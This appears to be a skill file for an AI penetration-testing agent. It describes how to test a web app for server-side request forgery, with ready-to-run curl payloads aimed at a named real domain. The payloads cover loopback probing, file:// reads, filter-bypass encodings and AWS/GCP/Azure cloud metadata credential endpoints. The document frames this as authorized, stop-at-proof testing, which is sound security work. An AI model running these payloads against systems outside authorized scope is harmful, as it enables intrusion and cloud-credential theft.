---
name: ssrf-cloud-metadata
description: Invoke this skill when an in-scope web app fetches a URL, hostname, or file on the server side (webhooks, URL preview/unfurl, PDF/image rendering, import-from-URL, SSO/OIDC metadata, XML/SVG parsing) and you want to test for SSRF — proving blind and full-read server-side requests and, where the target runs on a cloud provider, minimal non-destructive reach to the instance metadata service.
---

# ssrf-cloud-metadata: prove server-side request forgery to internal & metadata surfaces

An SSRF is the app making an HTTP(S)/other request to a destination you control. On a cloud host
it frequently reaches the **instance metadata service** (IMDS) and hands back credentials — the
single highest-impact SSRF outcome. A chained edge/origin shape ([[edge-origin-recon]]) often
hides an origin that talks freely to internal addresses the edge would never expose.

## Boundaries (read first)

- **Authorized, in-scope target only.** Confirm RoE allows active SSRF testing; record the
  decision as a fact.
- **Stop at proof.** The finding is a demonstrated server-side fetch you control, or one IMDS
  response. Do **not** enumerate every internal host, pivot deeper, or use recovered cloud
  credentials to touch provider APIs — retrieving a token is already the finding.
- **No credential use.** If IMDS returns a token/key, record its presence and metadata (role
  name, expiry), never the secret value in cleartext where avoidable, and never exercise it.
- **Non-destructive.** Read-only targets (GET metadata, internal status pages); no internal
  state-change via the gadget.

## Step 0 — Find the server-side fetch sinks

Map the surface first with [[api-recon]] and mine client JS with [[secrets-in-js]] for URL
parameters. Sinks worth probing: `url=`, `next=`, `redirect=`, `image=`, `callback=`,
`webhook=`, `feed=`, `import=`, `proxy=`, `dest=`, `domain=`, `host=`; any PDF/thumbnail/
screenshot renderer; XML/SVG/`<!ENTITY>` (XXE) inputs; OIDC/SAML metadata URLs.

## Step 1 — Prove the SSRF out-of-band (blind first)

Use a destination you control to confirm the server reaches out at all. Where an ARTEX
OAST/collaborator endpoint is available, use it; otherwise an in-scope host you can read logs on.

```sh
# the app fetches a URL param — point it at a callback you observe
curl -sSk -D - --max-time 15 \
  "https://smgeo.com.br/api/preview?url=http://OAST_HOST/ssrf-$(date +%s)"
```

A hit (DNS or HTTP) at the callback from the target's egress IP = blind SSRF confirmed. Note the
**source IP** — it identifies the origin/cloud egress.

## Step 2 — Full-read SSRF and internal reach

If the response reflects fetched content, escalate to reading internal-only destinations:

```sh
curl -sSk --max-time 15 "https://smgeo.com.br/api/preview?url=http://127.0.0.1/"        # loopback
curl -sSk --max-time 15 "https://smgeo.com.br/api/preview?url=http://127.0.0.1:8080/"   # side services
curl -sSk --max-time 15 "https://smgeo.com.br/api/preview?url=file:///etc/hostname"      # scheme abuse
```

Bypass common filters (one at a time; record which worked): alternate IP encodings
(`http://0x7f000001/`, `http://2130706433/`, `http://[::1]/`), DNS-rebinding hostnames,
`http://127.0.0.1.nip.io/`, adding credentials (`http://expected-host@127.0.0.1/`), and
redirect-follow gadgets where the app follows a 302 to an internal target.

## Step 3 — Cloud metadata (only if the host is on a cloud provider)

Identify the provider first (ASN/IP neighbourhood from recon, or a blind-SSRF egress IP). Hit the
**one** endpoint that proves reach, conservatively:

```sh
# GCP (Metadata-Flavor header required) — the infra here is GCP-hosted
curl -sSk --max-time 15 "https://smgeo.com.br/api/preview?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email" \
  -H 'X-Forwarded-Metadata-Flavor: Google'   # if the gadget forwards headers
# AWS IMDSv1
curl -sSk --max-time 15 "https://smgeo.com.br/api/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# Azure
curl -sSk --max-time 15 "https://smgeo.com.br/api/preview?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```

Reaching the service-account **email / role name** is sufficient proof. Stop before retrieving
the token where the email already demonstrates IMDS reach; if only the token endpoint proves it,
capture that **one** response and do not use it.

## Write-back

- **Finding** (`report_finding`): the confirmed SSRF — the exact request, the evidence (callback
  hit with source IP, reflected internal body, or the IMDS response), the filter bypass that
  worked, the cloud provider, and impact described conservatively ("origin reaches GCP IMDS;
  service-account `…` exposed; not exercised per RoE"). Proof basis `executed-live`. Register
  distinct sinks as separate findings. See [[finding-evidence]].
- **Fact** (`record_fact`): blind-only SSRF with no read primitive, filtered sinks and which
  encodings were rejected, the observed egress/source IP, and the provider inferred — leads for
  the planner. Source `target_response`/`tool_output`.
- **Assets** (`insert_assets`): internal hosts/ports proven reachable through the gadget, labelled
  as reached-via-SSRF.
- Tag with [[mitre-attack-mapping]] — T1190 *Exploit Public-Facing Application*, and T1552.005
  *Cloud Instance Metadata API* when IMDS is reached.
